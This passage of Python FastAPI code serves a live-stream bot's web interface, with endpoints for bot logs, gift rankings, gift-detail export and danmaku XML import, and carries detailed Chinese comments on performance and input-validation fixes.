#: 这一页是给人看/截图用的（多列排版），不是数据导出通道；一个热闹的房间
#: 一个月就可能有几万条，全量返回会给浏览器几千个 DOM 节点 —— 用户点开
#: 导出页就卡住，标签页甚至被 Chrome 判为无响应。截断时用响应头告诉前端，
#: 让界面明确说「只显示前 N 条，请缩小日期范围」，而不是静静地少一半。
_EXPORT_MAX_ROWS = 3000
#: 导出取数的分块大小。按 ts 顺序分批取，合并结果够 `_EXPORT_MAX_ROWS` 就停：
#: 实测 1 万 / 4 万 / 8 万行分别是 32 / 49 / 57ms，基本不随库大小涨；
#: 老的全表扫同样三档是 41 / 171 / 343ms。
_EXPORT_CHUNK_ROWS = 4000

#: 房间日志接口最多返回多少行 / 最多读多少字节。
#: `lines` 是外部输入，以前既不夹取也不限制字节数：
#:   - `lines=10**9` → 整个文件原样返回
#:   - `lines=-5` → `all_lines[5:]`，返回除前 5 行以外的**全部**
#:   - 而且 `read_text()` 在 async 端点里同步读整份文件 → 卡住事件循环
_MAX_LOG_TAIL_LINES = 5000
_MAX_LOG_TAIL_BYTES = 4 * 1024 * 1024


def _tail_text(path: Path, n_lines: int, max_bytes: int = _MAX_LOG_TAIL_BYTES) -> str:
    """从文件尾部读最多 `n_lines` 行（同步，调用方必须放 to_thread）。

    按块从尾部读，不会把几百 MB 的 bot.log 整份读进内存。
    """
    size = path.stat().st_size
    if size == 0:
        return ""
    budget = min(size, max_bytes)
    with path.open("rb") as fh:
        fh.seek(size - budget)
        raw = fh.read(budget)
    text = raw.decode("utf-8", errors="replace")
    if size > budget:
        # 丢掉被截断的首行（除非整块只有一行且它本来就是尾部）
        nl = text.find(chr(10))
        if nl >= 0 and nl + 1 < len(text):
            text = text[nl + 1:]
    lines = text.splitlines()
    if n_lines > 0 and len(lines) > n_lines:
        lines = lines[-n_lines:]
    return chr(10).join(lines)


def _room_db_path(room_id: str) -> Path:
    """返回房间的 SQLite 数据库路径（以 config.yaml 的 storage.sqlite_path 为准）。

    **不能写死 `data/bot.db`**。机器人写的是 `config.storage.sqlite_path`，
    而 WebUI 以前一律读 `data/bot.db`：
      - 用户改过 sqlite_path（或用了绝对路径）时，两边指向不同文件
      - `sqlite3.connect()` 会**顺手创建**一个空的 bot.db，于是接口返回空表
      - 表现出来就是「机器人明明在统计，页面上所有数字都是 0 / 暂无数据」，
        而真实数据的库就躺在旁边没人读
    按 mtime+size 缓存，避免每个请求都解析一次 YAML。
    """
    from app.config import get_room_path

    room_dir = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR)
    # 缓存键要带上 rooms 根目录：测试/多实例会把 _ROOMS_BASE_DIR 换掉，
    # 只按 room_id 缓存会串到另一个根目录下的同名房间。
    #
    # **不要在这里 `Path(...).resolve()`**：Windows 上每次 resolve 都是一次
    # `nt._getfinalpathname` 系统调用，而 `_read_room_json` / `_read_crash_info`
    # 每条都要走这里 → 一个房间一屏就 resolve 几十次。
    # 用 `room_dir` 的字符串（它已经是 `get_room_path` 解析过的绝对路径）当键。
    cache_key = f"{room_dir.parent}|{room_id}"
    cfg_path = room_dir / "config.yaml"
    try:
        st = cfg_path.stat()
    except OSError:
        return room_dir / "data" / "bot.db"

    cached = _ROOM_DB_PATH_CACHE.get(cache_key)
    if cached and cached[0] == st.st_mtime and cached[1] == st.st_size:
        return cached[2]
    # 上限必须有：房间删了重建、或 config.yaml 被反复保存，键按
    # (房间目录, mtime, size) 组合增长 —— 常驻几个月的服务会慢慢攒下去。
    # 房间数是有限的，留几百条足够命中。

    rel = "data/bot.db"
    try:
        raw = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
        storage = raw.get("storage") if isinstance(raw, dict) else None
        if isinstance(storage, dict) and storage.get("sqlite_path"):
            rel = str(storage["sqlite_path"])
    except Exception as exc:  # noqa: BLE001
        logger.debug("read sqlite_path failed (room %s): %s", room_id, exc)

    p = Path(rel)
    if not p.is_absolute():
        p = room_dir / p
    if len(_ROOM_DB_PATH_CACHE) >= _ROOM_DB_PATH_CACHE_MAX:
        _ROOM_DB_PATH_CACHE.clear()
    _ROOM_DB_PATH_CACHE[cache_key] = (st.st_mtime, st.st_size, p)
    return p


@app.get("/api/rooms/{room_id}/log/export")
async def api_room_log_export(room_id: str):
    """导出 Bot 日志为文本文件。"""
    from app.config import get_room_path
    log_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "bot.log"
    if not log_path.exists():
        return JSONResponse({"error": "日志文件不存在（房间可能还没运行过）"}, status_code=404)
    # 流式返回（FileResponse）而不是 read_text()：日志可能几十上百 MB，
    # 整份读进内存再交给 Response 会翻倍占用，还会卡住事件循环。
    try:
        return FileResponse(
            str(log_path),
            media_type="text/plain",
            filename=f"bot_{room_id}.log",
        )
    except Exception as exc:
        return _error_response(exc)


@app.post("/api/rooms/{room_id}/log/clear")
async def api_room_log_clear(room_id: str):
    """清空房间 Bot 日志文件。"""
    from app.config import get_room_path
    log_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "bot.log"
    try:
        if log_path.exists():
            log_path.write_text("", encoding="utf-8")
        return {"ok": True}
    except Exception as exc:
        return _error_response(exc)


@app.get("/api/rooms/{room_id}/log")
async def api_room_log(room_id: str, request: Request, lines: int = 200):
    """返回房间 Bot 日志的最新 N 行。"""
    from app.config import get_room_path
    log_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "bot.log"
    if not log_path.exists():
        return {"lines": []}
    # 夹取 `lines`：负数和巨大值都会出事，见 _MAX_LOG_TAIL_LINES 的注释
    try:
        want = int(lines)
    except (TypeError, ValueError):
        want = 200
    if want <= 0:
        want = 200
    want = min(want, _MAX_LOG_TAIL_LINES)
    try:
        # 同步读文件必须放线程：几十 MB 的日志会把事件循环卡住，
        # 期间守护进程巡检和其它接口全部停摆。
        text = await asyncio.to_thread(_tail_text, log_path, want)
        tail = text.splitlines() if text else []
        return {"lines": tail, "total": len(tail), "truncated_to": want}
    except Exception as exc:
        return _error_response(exc)


def _room_ranking_blocking(room_id: str, rStart: str, rEnd: str, rType: str) -> dict:
    """api_room_ranking 的同步实现（**必须**在线程里跑）。

    20 万行实测 190ms、100 万行约 1s。同步跑会把事件循环冻住 ——
    exe 模式下所有房间的机器人跟着一起哑。
    """
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"ranking": []}
    conn = _connect(db_path)
    try:
        cur = conn.cursor()

        where_clauses = ["1=1"]
        params: list[Any] = []

        # 日期过滤换算成 ts 区间：按配置时区算，而且能用 ts 索引
        # （直接写 ayabot_date(ts) 是逐行回调 Python，20 万行 0.6s vs 6ms）
        try:
            lo, hi = _day_bounds(rStart, rEnd, _room_tz(room_id))
        except ValueError:
            return JSONResponse({"error": "日期格式不对，应为 YYYY-MM-DD"}, status_code=400)
        if lo is not None:
            where_clauses.append("ts >= ?")
            params.append(lo)
        if hi is not None:
            where_clauses.append("ts <= ?")
            params.append(hi)

        if rType == "gift":
            where_clauses.append("is_blind_box = 0")
        elif rType == "blindbox":
            where_clauses.append("is_blind_box = 1")

        where_sql = " AND ".join(where_clauses)
        if where_clauses:
            where_sql += " AND event_type = 'SEND_GIFT'"
        else:
            where_sql = "event_type = 'SEND_GIFT'"

        cur.execute(f"""
            SELECT uid, uname,
                   COUNT(1) as cnt,
                   -- 「条」和「件」是两个不同的数：一次连送 20 个是 1 条 20 件。
                   -- 两个接口（这里和 /api/external/ranking）以前都把模糊的名字 `count`
                   -- 用在不同的口径上（这里条数、那里件数），第三方 overlay 同时接两个
                   -- 接口时会看到「榜上 86，详情 436」。现在显式各给一个字段。
                   COALESCE(SUM(gift_num), 0) as gift_num_total,
                   ROUND(SUM(CASE WHEN is_blind_box=1 THEN CAST(actual_value AS REAL) / 10.0 ELSE CAST(CASE WHEN json_valid(raw_json) THEN json_extract(raw_json, '$.total_coin') END AS REAL) / 1000.0 END), 2) as total,
                   ROUND(SUM(CAST(profit_value AS REAL) / 10.0), 2) as total_profit
            FROM gift_events WHERE {where_sql}
            GROUP BY uid
            -- **必须有确定性的并列打破规则**。只用 `total DESC` 时，两个总额相同的
            -- 用户（真实数据里 1.2000000000000002 和 1.2 都四舍五入成 1.2）谁在前
            -- 由 SQLite 排序器的内部顺序决定，两次刷新可能互换，用户看到排行在跳。
            -- 实测 1946287911 里 uid 1776266281(12条/12件) 与 13149587(3条/12件)
            -- 就是这种并列：一次 API 在前、一次 SQL 在前。
            ORDER BY total DESC, gift_num_total DESC, uid ASC LIMIT 50
        """, params)
        rows = cur.fetchall()
        conn.close()

        ranking = [
            # count 以前是写死的 0，对外调用方（overlay/脚本）拿到的条数永远是 0。
            # 现在 `count` = 事件条数（本接口的历史口径），另给 `event_count`（同义）
            # 和 `gift_count`（件数，= 各次连送数量之和）把两种口径写清楚。
            {"uid": r[0], "uname": r[1], "count": int(r[2] or 0),
             "event_count": int(r[2] or 0), "gift_count": int(r[3] or 0),
             "total": r[4] or 0, "total_profit": r[5] or 0}
            for r in rows
        ]
        return {"ranking": ranking}


    finally:
        # 查询中途抛异常也要关连接：Windows 上被 sqlite 打开的库文件
        # **不允许删除/替换**；overlay 这类高频轮询接口一旦持续报错，
        # 泄漏的句柄会把进程的文件句柄耗光。
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass

@app.get("/api/rooms/{room_id}/ranking")
async def api_room_ranking(room_id: str, rStart: str = "", rEnd: str = "", rType: str = "all"):
    """获取指定房间的送礼排行（DB 查询在线程里跑）。"""
    try:
        return await asyncio.to_thread(_room_ranking_blocking, room_id, rStart, rEnd, rType)
    except Exception as exc:
        # 必须返回 5xx：以前这里 return {"error": ...} 是 200，
        # 前端 `data.ranking || []` 拿不到列表就显示「暂无数据」——
        # 用户看到的就是「所有统计都是 0」，而真实原因（比如某行 raw_json 损坏导致
        # SQLite 报 malformed JSON）被完全吞掉了。
        logger.exception("room %s ranking failed", room_id)
        return _error_response(exc, "统计查询失败：")


@app.get("/api/rooms/{room_id}/user_gifts")
async def api_room_user_gifts(room_id: str, uid: int = 0, date: str = "", gift_type: str = "all"):
    """api_room_user_gifts —— 薄包装，真正的活在线程里跑。"""
    return await asyncio.to_thread(
        _api_room_user_gifts_blocking,
        room_id,
        uid,
        date,
        gift_type,
    )


def _api_room_user_gifts_blocking(room_id: str, uid: int = 0, date: str = "", gift_type: str = "all"):
    """获取指定房间某用户某天的送礼详情."""
    db_path = _room_db_path(room_id)
    if not db_path.exists() or not uid or not date:
        return []

    conn = None
    try:
        conn = _connect(db_path)
        cur = conn.cursor()

        where_extra = ""
        if gift_type == "gift":
            where_extra = " AND is_blind_box = 0"
        elif gift_type == "blindbox":
            where_extra = " AND is_blind_box = 1"

        cur.execute(f"""
            SELECT uid, uname, gift_name, gift_num, actual_value, ts, is_blind_box, id, raw_json
            FROM gift_events
            WHERE uid = ? AND ts >= ? AND ts <= ? AND event_type = 'SEND_GIFT'{where_extra}
            ORDER BY ts
        """, (uid, *_day_bounds(date, date, _room_tz(room_id))))
        rows = cur.fetchall()
        conn.close()

        import json as _json
        results = []
        # 合并字典：key = (batch_combo_id, gift_name) → merged entry
        merged = {}
        for r in rows:
            raw = _parse_raw_json(r[8])
            # 从 raw_json 解析实际价格、舰长等级、头像、礼物图标、batch_combo_id
            guard_level = 0
            avatar = ""
            gift_icon = ""
            actual_value = r[4]  # DB actual_value (for blindbox = item value)
            is_blind = bool(r[6])

            if not is_blind and raw:
                # 一般礼物：total_coin 单位是 1000=1元
                actual_value = round(int(raw.get("total_coin", 0) or 0) / 1000.0, 2)
            else:
                # 盲盒：DB actual_value 单位是角，/10 转元
                actual_value = round(actual_value / 10.0, 2)

            if raw:
                sender_info = raw.get("sender_uinfo", {}) or {}
                base = sender_info.get("base", {}) or {}
                avatar = base.get("face", "") or ""
                guard_info = sender_info.get("guard", {}) or None
                if guard_info:
                    guard_level = guard_info.get("level", 0) or 0
                medal = sender_info.get("medal", {}) or None
                if medal and not guard_level:
                    guard_level = medal.get("guard_level", 0) or 0
                gift_info = raw.get("gift_info", {}) or {}
                gift_icon = gift_info.get("img_basic", "") or gift_info.get("webp", "") or ""

            # 合并 key：batch_combo_id（短时间相同礼物合并）
            # 同 _export_all_blocking：没有 batch_combo_id 就不合并（用行 id 兜底），
            # 否则同一天送的两次同款礼物会变成一行。
            batch_key = raw.get("batch_combo_id") or ""
            merge_key = (batch_key or f"id:{r[7]}", r[2])

            if merge_key in merged:
                merged[merge_key]["gift_num"] += r[3]
                merged[merge_key]["actual_value"] += actual_value
            else:
                merged[merge_key] = {
                    "uid": r[0], "uname": r[1], "gift_name": r[2],
                    "gift_num": r[3], "actual_value": actual_value,
                    "ts": r[5], "is_blind_box": is_blind,
                    "id": r[7],
                    "guard_level": guard_level,
                    "avatar": avatar,
                    "gift_icon": gift_icon,
                }

        results = list(merged.values())
        return results
    except Exception as exc:  # noqa: BLE001
        # 以前是裸 `except: return []` —— 查库失败（库损坏 / 权限 / 锁超时）和
        # 「这一天真的没有送礼」在界面上完全一样，用户只会说「统计没了」。
        logger.warning("room %s user_gifts failed: %s", room_id, exc, exc_info=True)
        return _error_response(exc, "读取礼物明细失败：")
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass

def _guards_blocking(db_path: Path, rStart: str, rEnd: str, limit: int) -> dict:
    """大航海列表 + 汇总（同步，调用方必须 to_thread）。"""
    from app.storage import StatsStore  # noqa: PLC0415

    store = StatsStore(str(db_path))
    try:
        items = store.list_guard_events(date_from=rStart, date_to=rEnd, limit=limit)
        totals = store.get_guard_totals(date_from=rStart, date_to=rEnd)
        return {"items": items, "totals": totals}
    finally:
        try:
            store.close()
        except Exception:  # noqa: BLE001
            pass


@app.get("/api/rooms/{room_id}/guards")
async def api_room_guards(room_id: str, rStart: str = "", rEnd: str = "", limit: int = 200):
    """大航海（上舰）记录：列表 + 汇总."""
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return {"items": [], "totals": {"count": 0, "value": 0, "captain": 0, "commander": 0, "governor": 0}}
    try:
        # 大航海列表 + 汇总要读两次表，放线程里（和弹幕/排行同一类）
        return await asyncio.to_thread(
            _guards_blocking, db_path, rStart, rEnd, max(1, min(limit, 1000)))
    except Exception as exc:  # noqa: BLE001
        logger.warning("room %s guards query failed: %s", room_id, exc)
        return _error_response(exc)


@app.get("/api/rooms/{room_id}/user_dates")
async def api_room_user_dates(room_id: str, uid: int = 0):
    """api_room_user_dates —— 薄包装，真正的活在线程里跑。"""
    return await asyncio.to_thread(
        _api_room_user_dates_blocking,
        room_id,
        uid,
    )


def _api_room_user_dates_blocking(room_id: str, uid: int = 0):
    """获取指定房间某用户有送礼记录的所有日期."""
    db_path = _room_db_path(room_id)
    if not db_path.exists() or not uid:
        return []

    conn = None
    try:
        conn = _connect(db_path)
        cur = conn.cursor()
        cur.execute(
            "SELECT DISTINCT ayabot_date(ts) FROM gift_events WHERE uid = ? "
            "AND event_type = 'SEND_GIFT' ORDER BY ayabot_date(ts)",
            (uid,),
        )
        dates = [r[0] for r in cur.fetchall()]
        return dates
    except Exception as exc:  # noqa: BLE001
        # 静默返回 [] 会让日历变成「这个月一条记录都没有」，而真实原因是查库失败
        logger.warning("room %s user_dates failed: %s", room_id, exc, exc_info=True)
        return _error_response(exc, "读取有数据的日期失败：")
    finally:
        # **查询失败也要关连接**。以前 `conn.close()` 写在成功路径上，
        # 失败时连接泄漏 —— 而 Windows 上被 sqlite 打开的文件**不允删除/替换**，
        # 于是「库坏了想换一个」时用户会看到 WinError 32（另一个程序正在使用）。
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass

def _all_dates_blocking(db_path: Path) -> list[str]:
    """有送礼记录的日期列表（同步实现，必须在线程里跑）。

    这条 SQL 里 `ayabot_date(ts)` 是**逐行调用的 Python 回调**（为了按配置时区算日期），
    20 万行实测 0.35s、100 万行约 1.8s。它以前直接跑在事件循环里：
    exe 模式下 WebUI 和所有房间机器人共用一个循环，管理员打开导出页
    就会把每个房间卡住一两秒 —— 表现为「点了一下导出，机器人就哑了」。
    """
    conn = _connect(db_path)
    try:
        cur = conn.cursor()
        cur.execute(
            "SELECT DISTINCT ayabot_date(ts) FROM gift_events "
            "WHERE event_type = 'SEND_GIFT' ORDER BY ayabot_date(ts)"
        )
        return [r[0] for r in cur.fetchall() if r[0]]
    finally:
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass


@app.get("/api/rooms/{room_id}/all_dates")
async def api_room_all_dates(room_id: str):
    """获取指定房间内所有用户有送礼记录的日期（去重）."""
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return []
    try:
        return await asyncio.to_thread(_all_dates_blocking, db_path)
    except Exception as exc:  # noqa: BLE001
        # 和上面两个同理：日历里「全灰」和「查询失败」必须能区分开
        logger.warning("room %s all_dates failed: %s", room_id, exc, exc_info=True)
        return _error_response(exc, "读取日期列表失败：")


def _iter_export_rows(cur: sqlite3.Cursor, select_sql: str, params: list,
                      max_rows: int, state: dict):
    """按 ts 顺序把导出要用的行吐出来，够数就提前停。

    **为什么要分批**：导出一共只返回 `_EXPORT_MAX_ROWS` 条，以前却
    `fetchall()` 整张表再逐行 `json.loads`。逐行解析是纯 Python，在哪个线程里
    跑都会抢 GIL —— 主线程最长停顿实测 406ms（真 uvicorn + 8 万行库）。
    分批后取数和解析都只做前几千行，实测 1 万 / 4 万 / 8 万行分别是
    32 / 49 / 57ms，基本不随库大小涨。

    **为什么只对「按时间排序」提前停**：合并只可能把同一个
    `batch_combo_id` 的若干行并成一条，合并结果按首次出现的 ts 排序；
    按 ts 顺序扫时，前 N 条合并结果就是最终排序后的前 N 条，和全量扫
    再截断完全一致。换 value / uname 排序必须全量扫（要的是「最贵的
    N 条」，不是「最早 N 条里最贵的」）。

    一致性：多个 SELECT 之间实时机器人还在写库，所以调用方先 `BEGIN`
    钉一个读快照（WAL 下读事务开始后看到的是一致视图）。
    """
    if not state.get("fast"):
        cur.execute(select_sql, params)
        for row in cur.fetchall():
            yield row
        return

    offset = 0
    while True:
        cur.execute(select_sql + " LIMIT ? OFFSET ?",
                    [*params, _EXPORT_CHUNK_ROWS, offset])
        got = cur.fetchall()
        if not got:
            return
        offset += len(got)
        for row in got:
            yield row
        if len(got) < _EXPORT_CHUNK_ROWS:
            return                      # 扫完了，total 是准确值
        if max_rows and state.get("merged", 0) >= max_rows:
            state["exact"] = False      # 后面还有，但导出的前 N 条已经够了
            return


def _export_all_blocking(
    db_path: Path,
    date_from: str,
    date_to: str,
    gift_type: str,
    sort: str,
    uid: int,
    max_rows: int = _EXPORT_MAX_ROWS,
    dates: list[str] | None = None,
    exact_out: dict | None = None,
) -> tuple[list, int]:
    """导出明细的**同步**实现：按 ts 顺序分批取数 + 逐行 json.loads + 合并排序。

    必须放到线程里跑：20 万行实测 0.54s（取数 0.28s + 逐行解析 0.26s），
    100 万行约 2.7s。exe（冻结）模式下 WebUI 和所有房间机器人**共用同一个事件循环**，
    在循环里跑这段会让每个房间的发消息/弹幕处理全部卡住 ——
    用户的感觉就是「一点导出，机器人就不说话了」。

    按时间排序（导出页默认）时不再全表扫：合并结果够 `max_rows` 就提前停。
    实测（同一份代码，逐步加行数）：1 万行 32ms / 4 万行 49ms / 8 万行 57ms
    —— 几乎与库大小无关；老的全量扫同样三档是 41 / 171 / 343ms（线性涨）。
    `exact_out` 用来把「total 不是合并后条数」告诉调用方。
    """
    if not db_path.exists():
        return [], 0

    conn = _connect(db_path)
    try:
        cur = conn.cursor()

        conditions = ["event_type = 'SEND_GIFT'"]
        params: list = []

        # 日期过滤换算成 ts 区间（配置时区 + 走索引）；格式不对就当没有过滤。
        # `dates` 优先：导出页支持多选**不相邻**的日期，取 min/max 会把中间的
        # 日子一起导出来（用户只勾 1 号和 5 号，却拿到 1、2、3、5 号四天的数据）。
        ranges = _dates_to_ranges(dates, tzutil.tz_for_db_path(db_path)) if dates else None
        if ranges:
            ors = []
            for lo, hi in ranges:
                ors.append("(ts >= ? AND ts <= ?)")
                params.extend([lo, hi])
            conditions.append("(" + " OR ".join(ors) + ")")
        else:
            # **不合法日期不许静默变成「不限」**。以前这里是
            # `except ValueError: lo = hi = None` —— 用户把日期填错（手改 URL、
            # 书签里留着旧值）时，接口返回 200 + **整个房间的全部记录**，
            # 页面上却写着「按所选日期导出」。导出是一次性动作，多给的这批数据
            # 用户不会发现，也不会去核对。现在让 BadDateError 冒上去 → 400。
            lo, hi = _day_bounds(date_from, date_to, tzutil.tz_for_db_path(db_path))
            if lo is not None:
                conditions.append("ts >= ?")
                params.append(lo)
            if hi is not None:
                conditions.append("ts <= ?")
                params.append(hi)
        if gift_type == "gift":
            conditions.append("is_blind_box = 0")
        elif gift_type == "blindbox":
            conditions.append("is_blind_box = 1")
        if uid:
            conditions.append("uid = ?")
            params.append(uid)
        # 连击汇总（老库里的 COMBO_SEND 行）是前面若干条 SEND_GIFT 的合计副本，
        # 算进来会重复计数，而且它们的 total_coin 是 0 → 「导出了一堆 0 元记录」。
        conditions.append("event_type = 'SEND_GIFT'")

        where = " AND ".join(conditions)

        select_sql = f"""
            SELECT uid, uname, gift_name, gift_num, actual_value, ts, is_blind_box, id, raw_json
            FROM gift_events
            WHERE {where}
            ORDER BY ts ASC
        """

        # 分批取数需要多个 SELECT，之间必须看到**同一个快照**（实时机器人还在写库，
        # 不然同一条礼物可能在两批里各出现一次）。
        state = {"fast": bool(max_rows) and (sort or "ts") == "ts",
                 "merged": 0, "exact": True}
        try:
            conn.execute("BEGIN")
        except sqlite3.DatabaseError:
            state["fast"] = False   # 开不了显式事务就退回「一次取完」

        import json as _json
        merged: dict[tuple, dict] = {}
        for r in _iter_export_rows(cur, select_sql, params, max_rows, state):
            raw = _parse_raw_json(r[8])
            
            is_blind = bool(r[6])
            guard_level = 0
            avatar = ""
            gift_icon = ""
            actual_value = r[4]

            if not is_blind and raw:
                actual_value = round(int(raw.get("total_coin", 0) or 0) / 1000.0, 2)
            else:
                actual_value = round(actual_value / 10.0, 2)

            if raw:
                sender_info = raw.get("sender_uinfo", {}) or {}
                base = sender_info.get("base", {}) or {}
                avatar = base.get("face", "") or ""
                guard_info = sender_info.get("guard", {}) or None
                if guard_info:
                    guard_level = guard_info.get("level", 0) or 0
                medal = sender_info.get("medal", {}) or None
                if medal and not guard_level:
                    guard_level = medal.get("guard_level", 0) or 0
                gift_info = raw.get("gift_info", {}) or {}
                gift_icon = gift_info.get("img_basic", "") or gift_info.get("webp", "") or ""

            # 只有**真有 batch_combo_id**（旧协议连击分片）才合并。
            #
            # `batch_combo_id` 只存在于旧协议 SEND_GIFT：录播 XML 导入没有它
            # （danmaku_xml 的 payload 不写），SEND_GIFT_V2（protobuf）也没有它。
            # 以前空值直接当 key 用，于是 merge key 退化成 `(uid, "", gift_name)` ——
            # **同一个用户送的同一件礼物，不管隔多少天全部并成一行**，
            # 时间戳留最早那条：3 天各送 1 个辣条，导出显示「06-01 辣条 x3」。
            # 用户以为所有送礼都在那天，而且「明细导出」根本不是明细。
            # （界面上还有个「合并相同礼物」开关，那是用户手动勾的；这里是强制的。）
            # 用行 id 兜底 = 一条事件一行，不做任何隐式合并。
            batch_key = raw.get("batch_combo_id") or ""
            merge_key = (r[0], batch_key or f"id:{r[7]}", r[2])

            if merge_key in merged:
                merged[merge_key]["gift_num"] += r[3]
                merged[merge_key]["actual_value"] += actual_value
            else:
                merged[merge_key] = {
                    "uid": r[0], "uname": r[1], "gift_name": r[2],
                    "gift_num": r[3], "actual_value": actual_value,
                    "ts": r[5], "is_blind_box": is_blind,
                    "id": r[7],
                    "guard_level": guard_level,
                    "avatar": avatar,
                    "gift_icon": gift_icon,
                }
                # 只有「合并结果条数」变了才需要告诉取数器（它靠这个决定要不要提前停）
                state["merged"] = len(merged)

        results = list(merged.values())

        # 排序
        if sort == "uname":
            results.sort(key=lambda x: (x["uname"] or "", x["ts"] or 0))
        elif sort == "value":
            results.sort(key=lambda x: -(x["actual_value"] or 0))
        else:  # ts
            results.sort(key=lambda x: x["ts"] or 0)

        # **排序之后**再截断：否则「按价值排」拿到的是"随便 N 条里最贵的"。
        total = len(results)
        if max_rows and total > max_rows:
            results = results[:max_rows]
        # 提前停过（后面还有数据没扫）时 total 只是「扫到那批合并后的条数」，
        # 对用户没有意义（分块 4000 就报「至少 4000」，实际可能是 6 万）。
        # 这时给一个**准确且有解释力**的数：符合筛选条件的原始记录条数。
        # COUNT(*) 走 ts/dedupe 索引是纯 C 扫描（不抢 GIL），20 万行约 30ms。
        if not state["exact"]:
            try:
                cur.execute(f"SELECT COUNT(*) FROM gift_events WHERE {where}", params)
                raw_total = int(cur.fetchone()[0] or 0)
                if raw_total > total:
                    total = raw_total
                state["total_is_raw"] = True
            except sqlite3.DatabaseError:
                state["total_is_raw"] = False
        if exact_out is not None:
            exact_out["exact"] = bool(state["exact"])
            exact_out["total_is_raw"] = bool(state.get("total_is_raw"))
        return results, total
    finally:
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass


@app.get("/api/rooms/{room_id}/export_all")
async def api_room_export_all(
    room_id: str,
    date_from: str = "",
    date_to: str = "",
    gift_type: str = "all",
    sort: str = "ts",
    uid: int = 0,
    dates: str = "",
):
    """
    导出指定房间在日期范围内的送礼明细（聚合排序版）。

    Args:
        date_from: 起始日期 YYYY-MM-DD（留空不限）
        date_to: 结束日期 YYYY-MM-DD（留空不限）
        gift_type: all|gift|blindbox
        sort: ts|uname|value — 按时间/用户名/价值排序
        uid: 指定用户 UID（0=所有人）
        dates: 逗号分隔的日期列表（**优先于 date_from/date_to**）。
               导出页支持多选不相邻的日期，取 min/max 会把中间的日子一起导出来。
    """
    db_path = _room_db_path(room_id)
    if not db_path.exists():
        return []

    try:
        # 丢到线程里跑：数据库连接必须在线程内创建（sqlite 绑定创建它的线程）
        info: dict = {}
        rows, total = await asyncio.to_thread(
            _export_all_blocking, db_path, date_from, date_to, gift_type, sort, uid,
            _EXPORT_MAX_ROWS, [d for d in dates.split(",") if d.strip()] if dates else None,
            info)
        resp = JSONResponse(rows)
        # 响应体保持裸数组（旧前端不用改），截断信息走响应头
        resp.headers["X-Ayabot-Total-Rows"] = str(total)
        resp.headers["X-Ayabot-Truncated"] = "1" if total > len(rows) else "0"
        # 0 = total 是「原始记录条数」（按时间排序时提前停过，没有全量合并）
        resp.headers["X-Ayabot-Total-Exact"] = "1" if info.get("exact", True) else "0"
        resp.headers["X-Ayabot-Total-Raw"] = "1" if info.get("total_is_raw") else "0"
        return resp
    except Exception as exc:
        # 不要 return []：那会让"导出失败"和"没有数据"完全无法区分
        logger.exception("room %s export failed", room_id)
        return _error_response(exc, "导出失败：")


def _parse_raw_json(value) -> dict:
    """把 raw_json 列安全地解析成 dict。

    三种坏情况都会真实出现：写入被中断留下的半截 JSON、老版本写的空串、
    手工改库/迁移脚本写进来的 `null` 或列表。以前直接 `json.loads(...).get(...)`，
    一行坏数据就能让整个导出/明细接口抛异常（导出甚至是静默返回空列表）。
    """
    if not value:
        return {}
    try:
        obj = json.loads(value)
    except Exception:
        return {}
    return obj if isinstance(obj, dict) else {}


def _import_xml_blocking(
    room_id: str,
    db_path: str,
    raw: bytes,
    safe_name: str,
    source: str,
    price_map: dict,
    dry_run: bool,
    skip_overlap: bool,
) -> dict:
    """解析 + 写库。**同步函数，必须放到线程里跑**：

    - 一份几十 MB 的 XML 解析要几百毫秒到几秒
    - 上万条礼物逐行 INSERT 也要时间
    直接在 async 端点里跑会卡住 uvicorn 的事件循环，房间守护循环和其它请求都跟着卡。
    sqlite3 连接默认绑定创建它的线程，所以连接也在这里面建、在这里面关。
    """
    from app.danmaku_xml import (DanmakuXmlError, build_plan, parse_danmaku_xml,
                                 resolve_tz)
    from app.storage import StatsStore

    # 月份分桶必须和实时链路用同一个时区。实时那边是 config.runtime.timezone
    # （app/bot.py 的 _now()），这里如果图省事用系统本地时区，用户机器时区不匹配时
    # 同一场直播的实时数据和导入数据就会落到不同月份，按月查询的功能查不全。
    tz = None
    try:
        from app.config import load_config as _load_cfg
        from app.config import get_room_path as _get_room_path
        _room_cfg = _get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
        tz = resolve_tz(_load_cfg(str(_room_cfg)).runtime.timezone)
    except Exception:
        tz = None
    if tz is None:
        # 读不到房间配置就用全局配置时区兜底，绝不要退回系统本地时区 ——
        # 那会让写入的 month 与 SQL 里 ayabot_date() 的口径不一致
        tz = tzutil.get_tz()

    try:
        parsed = parse_danmaku_xml(raw, safe_name)
    except DanmakuXmlError as exc:
        return {"ok": False, "error": str(exc)}
    except Exception as exc:  # 解析崩溃也不要把 500 抛给用户
        logger.warning("import xml parse failed: %s", exc)
        return {"ok": False, "error": f"解析失败：{exc}"}

    plan = build_plan(parsed, price_map, source, tz=tz)
    stats = dict(plan.stats)

    store = StatsStore(db_path)
    try:
        # 重叠检测：同一时间段若已被实时记录过，提醒用户（导入会重复计算）
        overlap = 0
        overlap_guards = 0
        live_idx: dict[tuple[int, str, int], list[int]] = {}
        guard_seen: list[tuple[int, int, int]] = []
        if stats.get("start_ts") and stats.get("end_ts"):
            lo, hi = stats["start_ts"] - 5, stats["end_ts"] + 5
            live_idx = store.live_gift_index(lo, hi)
            guard_seen = store.guard_times(lo, hi)
            for ev, _key in plan.gifts:
                ts_list = live_idx.get((ev.uid, ev.gift_name, ev.gift_num)) or []
                if any(abs(t - ev.ts) <= 3 for t in ts_list):
                    overlap += 1
            for g in plan.guards:
                if any(uid == g["uid"] and lv == g["guard_level"] and abs(t - g["ts"]) <= 120
                       for uid, lv, t in guard_seen):
                    overlap_guards += 1
        stats["overlap_gifts"] = overlap
        stats["overlap_guards"] = overlap_guards
        stats["source"] = source

